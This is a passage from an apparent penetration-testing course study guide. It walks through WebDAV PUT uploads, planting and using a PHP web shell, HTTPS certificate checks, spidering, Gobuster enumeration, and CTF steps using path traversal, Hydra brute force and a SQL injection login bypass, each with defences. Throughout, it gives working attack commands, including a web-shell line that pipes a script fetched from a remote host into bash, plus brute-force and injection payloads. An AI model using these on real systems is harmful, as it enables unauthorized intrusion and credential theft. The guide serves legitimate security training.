3. A `GET` on the file confirms it is there and readable.
4. `DELETE` removes it, which is the cleanup step.
5. If the directory executes the file type, step 3 runs code instead of
   returning text.

**Hands-on.** The upload, then the confirmation, then the cleanup.

```bash
echo "Hello World" > hello.txt
curl -s -o /dev/null -w "%{http_code}\n" \
 http://192.191.151.3/uploads/ --upload-file hello.txt
```

Part by part:

- `echo ... > hello.txt` creates a small file to send.
- `--upload-file hello.txt` sends a `PUT` with that file as the body.
- The trailing slash on the URL tells the server the target is a directory.
- `-w "%{http_code}\n"` prints the result.

Sample output from the module:

```text
201
```

How to read it: `201 Created` means the file was written. A `405 Method Not
Allowed` would mean `PUT` is disabled. A `403 Forbidden` would mean the
directory exists but is not writable. The three codes separate three very
different worlds, and one request tells you which one you are in.

The delete, as the module sends it from a proxy:

```text
DELETE /uploads/hello.txt HTTP/1.1
Host: demo.ine.local
Cookie: PHPSESSID=4alhmvp4otdqb86sggbni8kfu7; Name=John
Referer: http://demo.ine.local/uploads
```

Variations:

- `curl -X DELETE http://host/uploads/hello.txt` does the same from the
  command line.
- `curl -X PROPFIND -H "Depth: 1" http://host/uploads/` lists the directory
  contents through WebDAV, which is often more revealing than a `GET`.
- `curl -X MKCOL http://host/uploads/newdir/` creates a directory, which
  proves write access without leaving a file.

Mistakes:

- Uploading to the wrong path. Without the trailing slash the server may treat
  the last segment as the filename and overwrite an existing file.
- Leaving the uploaded file behind. A `DELETE` is part of the test, and a
  clean lab is part of the professional habit.

**Worked example.** The module's `OPTIONS /uploads/` capture is the finding
that makes the rest possible. The response lists `DAV: 1,2`, `DAV:
<http://apache.org/dav/propset/fs/1>`, `MS-Author-Via: DAV`, and an `Allow`
header with twelve methods. `Content-Type: httpd/unix-directory` confirms the
path is a real directory. From that one response you know the directory is
writable, deletable and listable, and the next step is obvious.

**Lab question angle.** Expect a question that asks which header reveals
WebDAV. The answer is `DAV`, usually with `Allow` listing the authoring
methods. Expect a second question that asks which method writes a file. The
answer is `PUT`, and the `curl` flag is `--upload-file`.

**Why it works and how defenders stop it.** WebDAV works because it turns a
web server into a file server, which is convenient for authoring and
publishing. Defenders disable the module when it is not needed, require
authentication on the directory, and remove script execution from any
directory that accepts uploads. All three controls are configuration, which is
why this finding is a misconfiguration and not a code flaw.

**Memory aid.** `OPTIONS` asks, `PUT` writes, `GET` confirms, `DELETE`
cleans. Four requests, one shell away.

### 3.25 Uploading and Using a Web Shell

**In line.** A web shell is a script that runs the commands you pass it, and
the module's chain is upload, list, execute, read the output.

**Theory plus analogy.** The course uploads `/usr/share/webshells/php/
simple-backdoor.php` to `/uploads/` with `curl --upload-file`, then loads
`Index of /uploads` and sees `simple-backdoor.php` with a size of 328 bytes.
It then requests `/uploads/simple-backdoor.php?cmd=cat+/etc/*release|` and the
response body contains the host's `/etc/os-release` inside a `<pre>` block,
preceded by the comment `<!-- Simple PHP backdoor by DK
(http://michaeldaw.org) -->`.

Think of a service hatch in a restaurant kitchen. It is meant for plates. If
you can put your own hatch in the wall, you can pass anything through it, and
the kitchen will hand back whatever you ask for. The web shell is the hatch.

The technical detail is that the shell is three lines of PHP: read the `cmd`
parameter, run it with `system()` or `shell_exec()`, and print the output. The
`|` at the end of the command is a pipe with nothing after it, which is
harmless and is how the presenter typed it. The response headers show
`Content-Length: 425`, which is the size of the output plus the HTML wrapper.

The reason this works is architectural, not clever. The uploads directory is
inside the document root of a server that executes PHP. A file in that
directory is not data, it is code. The fix is not a better shell, it is
disabling execution in the upload directory.

**How it works.**

1. Find a directory that accepts `PUT`, or an upload form that accepts a
   script type.
2. Write a file with a script extension the server executes.
3. Confirm the file exists, through a directory listing or a `GET`.
4. Request the file with a command in a parameter.
5. Read the command output from the response body.
6. Use the output to plan the next step, which is usually privilege
   escalation.

**Hands-on.** The upload and the execution, in the module's own commands.

```bash
curl -s -o /dev/null -w "%{http_code}\n" \
 http://192.191.151.3/uploads/ \
 --upload-file /usr/share/webshells/php/simple-backdoor.php
```

Part by part:

- `--upload-file` sends the file as a `PUT` body.
- The path is the Kali webshell directory, which ships with several PHP
  shells.
- `-w "%{http_code}\n"` prints the status so you know the write succeeded.

Sample output:

```text
201
```

Then the execution:

```bash
curl -s "http://192.191.151.3/uploads/simple-backdoor.php?cmd=id"
```

Sample output shape:

```text
<!-- Simple PHP backdoor by DK (http://michaeldaw.org) -->
<pre>uid=33(www-data) gid=33(www-data) groups=33(www-data)
</pre>
```

How to read it: `uid=33(www-data)` is the web server user. That single line
sets the ceiling for everything that follows: you can read what `www-data` can
read, and you cannot read `/etc/shadow`. The next step is always to ask what
that user can do, which is the start of privilege escalation.

Variations:

- `?cmd=cat+/etc/passwd` reads the user list, which is world-readable.
- `?cmd=uname+-a` identifies the kernel, which is the input to a local
  privilege escalation search.
- `?cmd=curl+http://10.10.5.2:4444/shell.sh|bash` pulls and runs a script,
  which is how a web shell becomes a full session.

Mistakes:

- Uploading a shell with the wrong extension. A `.php.txt` file is not
  executed, and the upload looks successful.
- Forgetting to URL-encode the command. A space must be `+` or `%20`, and a
  pipe must be `%7C`, or the request breaks at the first space.

**Worked example.** The module's capture on page 31 is the proof. The request
is `GET /uploads/simple-backdoor.php?cmd=cat+/etc/*release|` and the response
contains `DISTRIB_ID=Ubuntu`, `DISTRIB_RELEASE=14.04`,
`DISTRIB_CODENAME=trusty`, `DISTRIB_DESCRIPTION="Ubuntu 14.04.5 LTS"`,
`PRETTY_NAME="Ubuntu 14.04.5 LTS"`, and `VERSION_ID="14.04"`. The web shell
turned a file upload into a command execution, and the command output named
the exact operating system version. That is the transition from web
vulnerability to host foothold.

**Lab question angle.** Expect a question that asks what a web shell gives
you. The answer is command execution as the web server user, not as root.
Expect a second question that asks why the upload succeeded. The answer is
that the directory was writable and the server executed the file type, which
is a configuration issue.

**Why it works and how defenders stop it.** A web shell works because the
server cannot tell a page from a payload. Defenders stop it by storing uploads
outside the document root, by serving them through a handler that forces a
download, by disabling script execution in the upload directory, by checking
the file type by content and not by name, and by monitoring for new files in
web-accessible directories. The last control is the one that catches what the
others miss.

**Memory aid.** Upload, list, execute, read. Four steps, and the first one is
the only one that needs a flaw.

### 3.26 HTTPS

**In one line.** HTTPS is HTTP carried inside TLS, so the conversation is
encrypted and the server is authenticated, but the application is exactly as
vulnerable as before.

**Theory plus analogy.** The course explains that HTTP requests are sent in
clear text by default and can be intercepted or mangled in transit, and that
HTTP does not provide strong authentication between the two parties. HTTPS is
the secure version, used to transmit data between a browser and a site. It
adds a layer of security by encrypting the data, protecting it from
unauthorized access and interception. It is also called HTTP Secure, and it
works by running HTTP over SSL or TLS. SSL and TLS are cryptographic protocols
that provide secure communication over a network.

Think of a sealed envelope with a wax seal. The envelope stops the postman
reading the letter. The seal proves the letter came from the person whose
crest is on it. Neither the envelope nor the seal says anything about whether
the letter contains a lie. HTTPS is the envelope and the seal, and nothing
more.

The technical detail has three parts. Confidentiality: the traffic is
encrypted, so a passive observer sees only the destination and the timing.
Integrity: a change in transit is detected, so an active attacker cannot
silently modify the response. Authentication: the certificate proves the
server is the one named in the URL, which is what stops a
man-in-the-middle. What HTTPS does not provide is application security. A
site with SQL injection over HTTPS is still injectable, and the attacker
simply uses HTTPS too.

The second detail is that TLS terminates somewhere. If a CDN or a reverse
proxy terminates TLS, the traffic between the proxy and the origin may be
plain HTTP. That is normal and it is why the `X-Forwarded-Proto` header
exists, and it is also why an attacker who reaches the internal network sees
clear text.

**How it works.**

1. The client connects to port 443 and sends a TLS ClientHello.
2. The server responds with its certificate and a ServerHello.
3. Both sides derive session keys, using a key exchange that never sends the
   key itself.
4. The client verifies the certificate against a trusted authority and the
   hostname.
5. HTTP is sent inside the encrypted channel.
6. The connection closes or is reused, exactly as with plain HTTP.

**Hands-on.** The certificate is the part you can inspect, and it often names
more hosts than the one you asked for.

```bash
openssl s_client -connect aniketpandey.tech:443 \
 -servername aniketpandey.tech </dev/null 2>/dev/null \
 | openssl x509 -noout -subject -issuer -dates
```

Part by part:

- `s_client` opens a TLS connection and prints the handshake.
- `-servername` sends the SNI value, which is required when one IP hosts many
  certificates.
- `</dev/null` closes standard input so the command exits instead of waiting.
- `openssl x509` parses the certificate and prints the fields you asked for.

Sample output shape:

```text
subject=CN = aniketpandey.tech
issuer=C = US, O = Let's Encrypt, CN = R11
notBefore=Nov  1 00:00:00 2026 GMT
notAfter=Jan 30 23:59:59 2027 GMT
```

How to read it: `subject` is the name the certificate is for, and it must
match the host you requested. `issuer` is the authority that signed it. The
dates bound its validity. A certificate that is expired, self-signed, or for a
different name is a finding, and it is also the reason `curl -k` exists and
why using it hides a real problem.

Variations:

- `-showcerts` prints the whole chain, which is how you spot a missing
  intermediate.
- `nmap -p 443 --script ssl-enum-ciphers host` lists the supported protocol
  versions and ciphers, which is how you find TLS 1.0 still enabled.
- `curl -sI https://host/` confirms the redirect from HTTP to HTTPS and the
  `Strict-Transport-Security` header.

Mistakes:

- Treating HTTPS as a security rating. It proves the channel, not the
  application.
- Ignoring the redirect chain. A site that serves content over HTTP before
  redirecting has already leaked the first request.

**Worked example.** The module's own domain capture on page 27 is the cleanest
HTTPS lesson in the deck. `curl -v -A "aniket" -X OPTIONS aniketpandey.tech`
connects on port 80 and receives `HTTP/1.0 308 Permanent Redirect` with
`Location: https://aniketpandey.tech/` and `server: Vercel`. The server refuses
to serve the application over plain HTTP and sends the client to TLS. That is
the correct configuration, and it is visible in one request.

**Lab question angle.** Expect a question that asks what HTTPS protects. The
answer is data in transit: confidentiality, integrity and server
authentication. Expect a second question that asks whether HTTPS stops SQL
injection. The answer is no, because the injection happens after decryption,
inside the application.

**Why it works and how defenders stop it.** HTTPS works because the
certificate binds a name to a key, and the browser trusts a set of authorities
to vouch for that binding. Defenders add `Strict-Transport-Security` so the
browser refuses plain HTTP after the first visit, redirect all HTTP to HTTPS,
use modern TLS versions only, and keep the certificate renewed. None of that
touches the application, which is why the rest of this module still matters.

**Memory aid.** HTTPS is a sealed envelope with a wax seal. It hides the
letter and proves the sender. It does not read the letter for you.

### 3.27 Spidering and Crawling

**In one line.** Spidering follows links automatically and is loud. Crawling
navigates, submits forms and logs in, and is quiet.

**Theory plus analogy.** The course defines spidering as automatically
discovering new resources on a site. It starts from a list of target URLs
called seeds, visits them, collects the hyperlinks in each page, adds them to
the list, and repeats recursively. It is loud, so it is an active information
gathering technique. OWASP ZAP's Spider automates it.

Crawling is navigating around the application, following links, submitting
forms and logging in where possible, with the objective of mapping and
cataloguing the application and its navigational paths. It is typically
passive, because the engagement is through what is publicly accessible. Burp
Suite's passive crawler helps map the application.

Think of a library. A spider is a robot that walks every aisle and photographs
every shelf label, at speed, with the lights on. A crawler is a reader who
walks the aisles a visitor would walk, opens the books a visitor would open,
and writes down the route. The robot covers more. The reader understands more.

The technical detail is the difference between breadth and depth. A spider
maximizes coverage: it wants every URL it can reach. A crawler maximizes
fidelity: it wants the URLs a real user would reach, in the order they would
reach them, including the ones behind a login. For a pentest you want both,
and you want the crawler first, because the spider will follow logout links
and destroy your session.

The second detail is that both are detectable. A spider requests hundreds of
URLs per minute with no assets, no cookies and a fixed user agent. That
pattern is trivial to block, which is why the course calls spidering loud and
crawling passive.

**How it works.**

1. Seed the tool with one or more starting URLs.
2. Fetch each URL and parse the response for links, forms and scripts.
3. Add new URLs to the queue, and skip the ones already seen.
4. Repeat until the queue is empty or a limit is reached.
5. Record the result as a site map, with parameters and methods.

**Hands-on.** The quiet version of the same idea is a single request that
reads the links out of one page. That is what a crawler does at each step.

```bash
curl -s http://target.ine.local/ | grep -oE 'href="[^"]+"' | sort -u
```

Part by part:

- `-s` hides the progress meter.
- `grep -oE 'href="[^"]+"'` prints every link target, one per line.
- `sort -u` removes duplicates, which is what a crawler's queue does.

Sample output shape:

```text
href="/"
href="/about"
href="/login"
href="/logout"
```

How to read it: four links, three of which are in the navigation bar. The
fourth, `/logout`, is a trap for a spider: following it ends the session. A
crawler that knows what `/logout` does will skip it. A spider will not.

Variations:

- `grep -oE 'action="[^"]+"'` finds form targets, which are the endpoints that
  accept input.
- `grep -oE 'src="[^"]+\.js"'` finds scripts, which is where the API calls
  live.
- `grep -oE '\?[a-zA-Z_]+='` finds parameter names in links, which is the
  start of an input inventory.

Mistakes:

- Running a spider against a production site without permission. It is loud,
  it fills logs, and it can trigger an incident response.
- Letting a spider follow logout, delete or unsubscribe links. Configure an
  exclusion list before you start.

**Worked example.** In CTF 1 the visible navigation offers Home, Login and
About. A spider starting at `/` would find those three and stop, because
`/secured` is not linked. That is exactly why the CTF brief says "explore the
structure of the server's directories" for flag 2. The lesson is that
spidering finds what is linked, and directory bruteforcing finds what is not.
The module uses both, in that order.

**Lab question angle.** Expect a question that asks which technique is active
and which is passive. Spidering is active and loud. Crawling is passive and
quiet. Expect a second question that asks what a seed is. The answer is a
starting URL.

**Why it works and how defenders stop it.** Both techniques work because
applications are built from links, and links are the map. Defenders stop them
with `robots.txt` as a hint rather than a control, rate limiting, a WAF that
blocks a user agent with no assets, and by not linking sensitive paths at all.
The last one is why directory bruteforcing still works.

**Memory aid.** Spider runs. Crawler walks. One covers ground, the other
covers the route.

### 3.28 CTF 1: Recon and Flags 1 and 2

**In one line.** The first two flags come from a directory listing and a path
traversal, and both start with one Gobuster run.

**Theory plus analogy.** The CTF brief gives four flags and three wordlists.
Flag 1 is a file named `flag.txt` in the root directory. Flag 2 is hidden in
the server's directory structure. Flag 3 is a weak login. Flag 4 is an
injection in the login form. The tools are Nmap, Gobuster and Hydra.

Think of a building with a public lobby. The lobby has a signboard listing
three offices. The building also has a basement, a service corridor and a roof
access, none of which are on the sign. Flag 1 is in the basement, and flag 2
is in the corridor. You find them by walking the corridors, not by reading the
sign.

The technical detail is the order. Recon first, because the flags are placed
where the recon leads. Gobuster against `common.txt` returns four paths, and
one of them, `/secured`, is the corridor. The file viewer on the front page
takes a `file` parameter, which is the basement door.

**How it works.**

1. Run Gobuster with the provided wordlist against the target.
2. Read the four results and note the status codes.
3. Visit `/secured/` and read the directory listing.
4. Read `/secured/flag.txt` for flag 2.
5. Find the `view_file?file=` parameter on the front page.
6. Traverse to the filesystem root and read `flag.txt` for flag 1.

**Hands-on.** The recon command, exactly as the module runs it.

```bash
gobuster dir -w /usr/share/wordlists/dirb/common.txt \
 --url http://target.ine.local
```

Part by part:

- `dir` selects directory and file enumeration mode.
- `-w` takes the wordlist. `common.txt` is about 4,600 entries.
- `--url` is the base URL. Every word is appended to it.
- The default negative status is `404`, so anything else is printed.

Sample output from the module:

```text
/about (Status: 200) [Size: 2858]
/login (Status: 200) [Size: 3377]
/logout (Status: 302) [Size: 189] [--> /]
/secured (Status: 308) [Size: 251] [--> http://target.ine.local/secured/]
Progress: 4614 / 4615 (99.98%)
```

How to read it: `/about` and `/login` are ordinary pages. `/logout` redirects
to `/`, which means it expects a session. `/secured` redirects to itself with
a trailing slash, which is the classic signature of a directory. That last
line is the finding, and the next request is `/secured/`.

Then the two flags:

```text
target.ine.local/secured/flag.txt
FLAG2_05b4fa9d2b1e49e2bcebf4c6aaef6a92
```

```text
target.ine.local/view_file?file=../../../../flag.txt
FLAG1_556aa9542f7d436498429d6e1fa6a230
```

Variations:

- `-x php,html,txt` adds extensions, which finds `flag.txt` directly if the
  directory listing is disabled.
- `-b 403,404` hides forbidden and missing results, which reduces noise on a
  large site.
- `--no-error` hides connection errors, which is useful when a WAF starts
  dropping requests.

Mistakes:

- Stopping at the first 200. The interesting result here is the 308, because
  it names a directory that is not linked.
- Forgetting `--path-as-is` on the traversal. Without it, `curl` collapses the
  `../` before sending, and the test looks negative.

**Worked example.** The module's sequence is a clean two-step. Gobuster finds
`/secured` with a 308. A browser visit to `/secured/` shows a directory
listing with `flag.txt`. Reading it gives flag 2. Then the front page's file
viewer, which takes `file=file1.txt`, is given `../../../../flag.txt` and
returns flag 1. Two flags, two different flaws: an exposed directory and a
path traversal. Neither needed a payload more complex than a filename.

**Lab question angle.** Expect a question that asks which status code reveals
a directory. The answer is a `301` or `308` redirect to the same path with a
trailing slash. Expect a second question that asks what `../` does. The answer
is move up one directory, and four of them reach the filesystem root from a
typical web root.

**Why it works and how defenders stop it.** The directory listing works
because the server was configured to show it. The traversal works because the
application passed user input to a file read without checking the result. The
defences are separate: turn off directory listing, and resolve the requested
path against a fixed base and reject anything outside it.

**Memory aid.** Gobuster finds the corridor. The listing opens it. The
parameter walks out of the building.

### 3.29 CTF 1: Brute Force and Flag 3

**In one line.** Flag 3 is behind a login form with a weak password, and Hydra
finds it by trying a short list of users against a short list of passwords.

**Theory plus analogy.** The brief says the login form is weak and that trying
combinations will reveal the next flag. The module runs Hydra with the
`top-usernames-shortlist.txt` list and the `100-common-passwords.txt` list
against the form, with a failure string of `Invalid username or password`. The
result is `guest:butterfly1`. The profile page then shows flag 3.

Think of a row of lockers with three-digit combination locks. You do not pick
the lock. You try 000, 001, 002, and you stop when one opens. The only skill
is knowing which lock to try and how to tell when it opens.

The technical detail is the failure condition. Hydra needs to know whether an
attempt succeeded, and it learns that from the response. The module uses
`F=Invalid username or password`, which means "if this string appears, the
attempt failed". The alternative is `S=`, which names a success string. Get
the condition wrong and Hydra reports every attempt as a hit or none at all.

The second detail is the form format. `http-post-form` takes
`"/path:body:condition"`. The body uses `^USER^` and `^PASS^` as placeholders.
The path is `/login`, not the full URL, because the host is given separately.

**How it works.**

1. Identify the form's action path, method and field names.
2. Find a string that appears only on failure, or only on success.
3. Build the Hydra argument: path, body with placeholders, condition.
4. Supply a user list and a password list.
5. Run, and read the credential from the hit line.

**Hands-on.** The module's command, wrapped to fit.

```bash
hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
 -P /root/Desktop/wordlists/100-common-passwords.txt \
 target.ine.local http-post-form \
 "/login:username=^USER^&password=^PASS^:F=Invalid username or password"
```

Part by part:

- `-L` is a list of usernames. A capital letter means a file, a lowercase
  letter means a single value.
- `-P` is a list of passwords, same convention.
- `target.ine.local` is the host, with no scheme and no path.
- `http-post-form` selects the form module.
- The quoted argument is `path:body:condition`.
- `^USER^` and `^PASS^` are replaced on each attempt.
- `F=` marks the failure string.

Sample output from the module:

```text
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak
[DATA] max 16 tasks per 1 server, overall 16 tasks,
 1700 login tries (1:17/p:100), ~107 tries per task
[DATA] attacking http-post-form:
 //target.ine.local:80/login:
 username=^USER^&password=^PASS^:F=Invalid username or password
[80][http-post-form] host: target.ine.local
 login: guest password: butterfly1
```

How to read it: `1700 login tries` is 17 users times 100 passwords. The last
line is the hit, and it names the host, the user and the password. From there
the login page accepts `guest:butterfly1` and the profile page shows
`FLAG3_b19f2a2669e9462db4a0678a6c955301`.

Variations:

- `-l admin` tests a single username, which is faster when you already know
  the account.
- `-t 4` reduces parallel tasks, which is how you avoid locking an account or
  tripping a rate limit.
- `-f` stops at the first hit, which is what you want when one credential is
  enough.
- `-V` prints every attempt, which is useful for debugging a wrong condition.

Mistakes:

- Using the full URL in the module argument. Hydra wants the path only.
- Guessing the failure string. Fetch the form, submit a wrong password, and
  read the response. The string must be exact, including case.
- Running a large list against a real target. Account lockout is a real
  control, and a locked account is a failed engagement.

**Worked example.** The module's hit is `guest:butterfly1`, a username from
the top-usernames list and a password from the 100-common list. That is the
whole point of the exercise: the credential was in two public wordlists, and
the form had no lockout, no delay and no CAPTCHA. The profile page then
returned `FLAG3_b19f2a2669e9462db4a0678a6c955301` along with a name, a phone
number and an address, which is exactly the kind of data a weak login exposes.

**Lab question angle.** Expect a question that asks what Hydra needs to
recognise a failed login. The answer is a failure string, or a success string
as the alternative. Expect a second question that asks which flag in the
`http-post-form` argument is the path. The answer is the first field, before
the first colon.

**Why it works and how defenders stop it.** Brute force works because
passwords are predictable and forms are cheap to submit. Defenders add
lockout after a small number of failures, rate limiting per IP and per
account, a CAPTCHA, multi-factor authentication, and a check against a list of
breached passwords. Any one of those makes the attack uneconomic.

**Memory aid.** Path, body, condition. Three fields, two placeholders, one
hit line.

### 3.30 CTF 1: SQL Injection and Flag 4

**In one line.** Flag 4 is behind the same login form, and the payload
`admin' OR "1=1"; --` makes the query true for the admin account.

**Theory plus analogy.** The brief says the login form behaves oddly with
unexpected inputs and suggests injection to reach the admin account. The
module types `admin' OR "1=1"; --` into the username field and gets the admin
profile, which contains `FLAG4_f370893e50bc4ef0ad9d574737e4d4c7`.

Think of a form that asks "who are you?" and then builds a sentence: "Let in
[answer] if the password matches". If the answer is `admin' OR "1=1"; --`, the
sentence becomes "Let in admin, or anything that is true, and ignore the
rest". The second half of the sentence is commented out, so the password check
never runs.

The technical detail is the three parts of the payload. `admin'` closes the
string literal that the application opened around the username. `OR "1=1"`
adds a condition that is always true, so the `WHERE` clause matches a row
whatever the password is. `; --` ends the statement and comments out the rest,
which removes the password comparison. The double quote around `1=1` is
MySQL's way of allowing a string literal where a number is expected, and it is
why this payload works on MySQL and needs adjusting on other engines.

The second detail is that the payload is a guess about the query. The
application might use a prepared statement, in which case the payload is
treated as a literal string and the login fails. The fact that it works tells
you the query is built by concatenation, which is the actual finding.

**How it works.**

1. The application builds a query by joining a fixed string and the input.
2. The input closes the string literal early.
3. The input adds a condition that is always true.
4. The input comments out the rest of the query, including the password check.
5. The database returns the first matching row, which is the admin.
6. The application sets a session for that row and shows the profile.

**Hands-on.** The payload, sent with `curl` so you can see the response
without a browser.

```bash
curl -s -X POST http://target.ine.local/login \
 --data-urlencode "username=admin' OR \"1=1\"; --" \
 --data-urlencode "password=x" -o admin.html -w "%{http_code}\n"
```

Part by part:

- `--data-urlencode` encodes the payload correctly, which matters because it
  contains spaces, quotes and a semicolon.
- The payload is `admin' OR "1=1"; --`.
- `password=x` is any value, because the payload removes the check.
- `-o admin.html` saves the response so you can search it for the flag.

Sample output shape:

```text
302
```

How to read it: a `302` where a wrong password gave a `200` with an error is
the signal. The redirect means the application believed the login. Follow it
with the cookie jar and the profile page contains `Admin Account`, a phone
number, an address, and the flag.

Variations:

- `admin'-- -` is the shortest version, which comments out the password check
  without needing the `OR`.
- `' OR 1=1 LIMIT 1-- -` returns the first row when the application expects
  one.
- `admin' AND SLEEP(5)-- -` is the blind version, which proves injection by
  the delay even when no data is returned.

Mistakes:

- Sending the payload without URL encoding. The space breaks the request line
  and the server sees a malformed body.
- Assuming every engine accepts the same syntax. `--` needs a trailing space
  in MySQL, `#` works there too, and SQL Server uses `--` without the space.

**Worked example.** The module's capture shows the browser's save-password
prompt with `admin' OR "1=1"; --` in the username field, and the resulting
page headed `Admin Account` with `8876743810`, `56 Admin St, NY` and
`FLAG4_f370893e50bc4ef0ad9d574737e4d4c7`. The prompt is a detail worth
noticing: the browser offered to save the payload as a password, which means
the form submitted normally and the server accepted the string.

**Lab question angle.** Expect a question that asks what the single quote does
in a SQL injection payload. The answer is close the string literal. Expect a
second question that asks why the comment is needed. The answer is to remove
the password check that follows.

**Why it works and how defenders stop it.** SQL injection works because the
query and the data share one channel. Defenders separate them with parameterized
queries, which send the query and the values as separate messages so the
database never parses a value as code. Input validation and a WAF help, but
parameterization is the control that removes the flaw.

**Memory aid.** Close the quote, make it true, comment the rest. Three moves,
one login bypass.

### 3.31 File and Directory Bruteforcing

**In one line.** File and directory bruteforcing asks the server for thousands
of names it never linked, and reports the ones that exist.

**Theory plus analogy.** The course defines it as a technique to discover
hidden or unlinked files, directories and endpoints. Applications expose only
a subset of their structure through visible links and menus. Behind the scenes
there may be admin panels such as `/admin` and `/dashboard`, backup files with
extensions such as `.bak`, `.old` and `.zip`, development endpoints such as
`/test`, `/dev` and `/staging`, API routes not referenced in the frontend, and
configuration or debug files.

It gives four reasons to do it. Expand the attack surface by finding
functionality that was not meant to be public. Identify sensitive entry points
such as admin portals, internal tools, upload directories and APIs. Find
misconfigurations such as exposed backups, source files and forgotten
development artefacts. Enable further attacks, because a discovered endpoint
may lead to authentication bypass, file upload, information disclosure, SQL
injection, XSS or logic flaws.

Think of a hotel with a hundred rooms and a directory board that lists ten.
The other ninety exist, and the cleaners know their numbers. Bruteforcing is
trying every room number in order and noting which doors open.

The technical detail is that the technique works because names are guessable.
Developers use the same words: admin, backup, test, dev, api, config, upload,
old, tmp. A wordlist is a list of those words, and `common.txt` is the
best-known one. The technique fails only when the name is random, which is
rare because random names are hard for developers to remember too.

The second detail is the status code. A `200` means the path exists and is
readable. A `301` or `308` means it exists and redirects, usually to add a
slash. A `403` means it exists and is forbidden, which is still a finding. A
`404` means it does not exist, and a `500` means it exists and broke, which is
often the most interesting result of all.

**How it works.**

1. Choose a wordlist that matches the target's technology.
2. Send one request per word, with a small number of threads.
3. Compare each response to the baseline for a missing path.
4. Report the responses that differ, with their status and size.
5. Investigate each hit by hand, because a hit is a lead, not a finding.

**Hands-on.** The baseline is the first thing to establish, because every
result is judged against it.

```bash
curl -s -o /dev/null -w "%{http_code} %{size_download}\n" \
 http://target.ine.local/thisdoesnotexist12345
```

Part by part:

- The path is a random string that cannot exist.
- `-w` prints the status and the size, which is the baseline.

Sample output shape:

```text
404 285
```

How to read it: a missing path returns `404` with a 285-byte error page. Any
result with a different status or a different size is a candidate. That is why
size matters: a server that returns `200` with a custom error page will make
every word look like a hit, and the size is the only thing that separates them.

Variations:

- `-w "%{http_code} %{size_download} %{content_type}\n"` adds the type, which
  separates a page from a file.
- `-I` sends `HEAD`, which is faster and avoids downloading large files.
- `-L` follows redirects, which is how you confirm a `301` leads somewhere
  real.

Mistakes:

- Skipping the baseline. Without it you cannot tell a hit from a custom error
  page.
- Using a huge list on a slow target. Start with `common.txt`, then move to a
  larger list only if the first pass is thin.

**Worked example.** In CTF 1 the baseline is a `404`, and Gobuster's default
negative status is `404`, so every non-404 result is printed. Four results
appear, and one of them, `/secured` with a `308`, is the path the whole CTF
depends on. The wordlist was `common.txt`, the most ordinary list available,
which is the lesson: the hidden directory was named with a common word.

**Lab question angle.** Expect a question that asks why a `403` is still a
finding. The answer is that it confirms the path exists, which is information
even without access. Expect a second question that asks what a baseline is
for. The answer is to separate a real hit from a custom error page.

**Why it works and how defenders stop it.** Bruteforcing works because names
are predictable and the server answers every request. Defenders return a
consistent `404` for everything, rate limit by IP, block a user agent with no
assets, and remove the files that should not be there. The last one is the
real fix: a backup file that is not on the server cannot be found.

**Memory aid.** Guess the name, read the code, check the size. Three signals,
one lead.

### 3.32 Gobuster

**In one line.** Gobuster is a fast Go-based enumerator with three modes, and
`dir` mode is the one this module uses.

**Theory plus analogy.** The course describes Gobuster as a fast command-line
enumeration tool written in Go, used during reconnaissance and enumeration. It
performs bruteforce-style discovery using wordlists and is designed to be
efficient, simple and scriptable. It supports three modes. `dir` bruteforces
directories and files, supports extensions, filters by status code, and
uncovers hidden routes. `vhost` discovers hidden virtual hosts, which matters
when applications behave differently per hostname. `dns` bruteforces
subdomains with DNS queries, which maps the wider ecosystem.

Think of a master key ring with three rings on it. One ring opens doors in
this building. One ring opens doors in other buildings on the same street that
share an address. One ring opens mailboxes. Same idea, three different locks.

The technical detail is why Go matters. Gobuster runs requests concurrently
with goroutines, so it is much faster than a shell loop and much lighter than
a browser-based scanner. That speed is also why it is loud: ten threads by
default, and each thread is a request. On a lab target that is fine. On a
production target it is an incident.

The second detail is the filter. `-b` takes a comma-separated list of status
codes to hide. `-x` takes extensions to append. `-s` takes the status codes to
show, which is the inverse. Using `-b` is usually better, because it keeps
unexpected codes visible.

**How it works.**

1. Gobuster reads the wordlist into memory.
2. It builds a queue of URLs by joining the base URL and each word.
3. It sends requests with a fixed number of threads.
4. It compares each status to the negative list.
5. It prints the results that survive, with status and size.
6. It prints a progress line, which is why the output ends with a percentage.

**Hands-on.** The module's two commands, the plain run and the filtered run.

```bash
gobuster dir -u http://demo.ine.local \
 -w /usr/share/wordlists/dirb/common.txt
```

```bash
gobuster dir -u http://demo.ine.local \
 -w /usr/share/wordlists/dirb/common.txt -b 403,404,301
```

Part by part:

- `dir` is the mode. `vhost` and `dns` are the others.
- `-u` is the base URL. `--url` is the long form.
- `-w` is the wordlist path.
- `-b` hides the listed status codes. Here it hides forbidden, missing and
  permanently moved results.
- The default thread count is 10, and the default timeout is 10 seconds.

Sample output from the module:

```text
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
[+] Url: http://demo.ine.local
[+] Method: GET
[+] Threads: 10
[+] Wordlist: /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes: 404
[+] User Agent: gobuster/3.6
[+] Timeout: 10s
```

How to read it: the header block is a record of exactly what was run, which
is what you paste into a report. `Negative Status codes: 404` is the filter in
effect. If you add `-b 403,404,301`, that line changes to list all three, and
the result set shrinks.

Variations:

- `-x php,html,txt` appends extensions, which finds `index.php` and `flag.txt`.
- `-t 20` raises the thread count, which is faster and louder.
- `--exclude-length 285` hides every response of that size, which removes a
  custom error page.
- `vhost -u http://host -w list.txt` switches to virtual host mode, which is
  how you find a site that shares an IP but not a name.

Mistakes:

- Running `dir` mode against a host that needs a `Host` header. Use `vhost`
  mode, or add `-H "Host: name"`.
- Ignoring the progress line. `Progress: 4614 / 4615` means the run finished.
  A run that stops at 40 percent was interrupted, and the results are partial.

**Worked example.** The CTF 1 run used `common.txt` and found four paths in
4,615 requests. The demo run on page 39 shows the same tool against a different
host with the same wordlist, and the filtered run adds `-b 403,404,301` to cut
the noise. Two runs, same tool, different question: one asks "what is here?",
the other asks "what is here that is not obviously missing?".

**Lab question angle.** Expect a question that asks which Gobuster mode finds
virtual hosts. The answer is `vhost`. Expect a second question that asks what
`-b` does. The answer is hide the listed status codes, which is a negative
filter.

**Why it works and how defenders stop it.** Gobuster works because HTTP has no
rate limit by default and names are predictable. Defenders rate limit, block
the user agent, return a uniform `404`, and monitor for a single IP requesting
thousands of paths in a minute. That last detection is easy and rarely
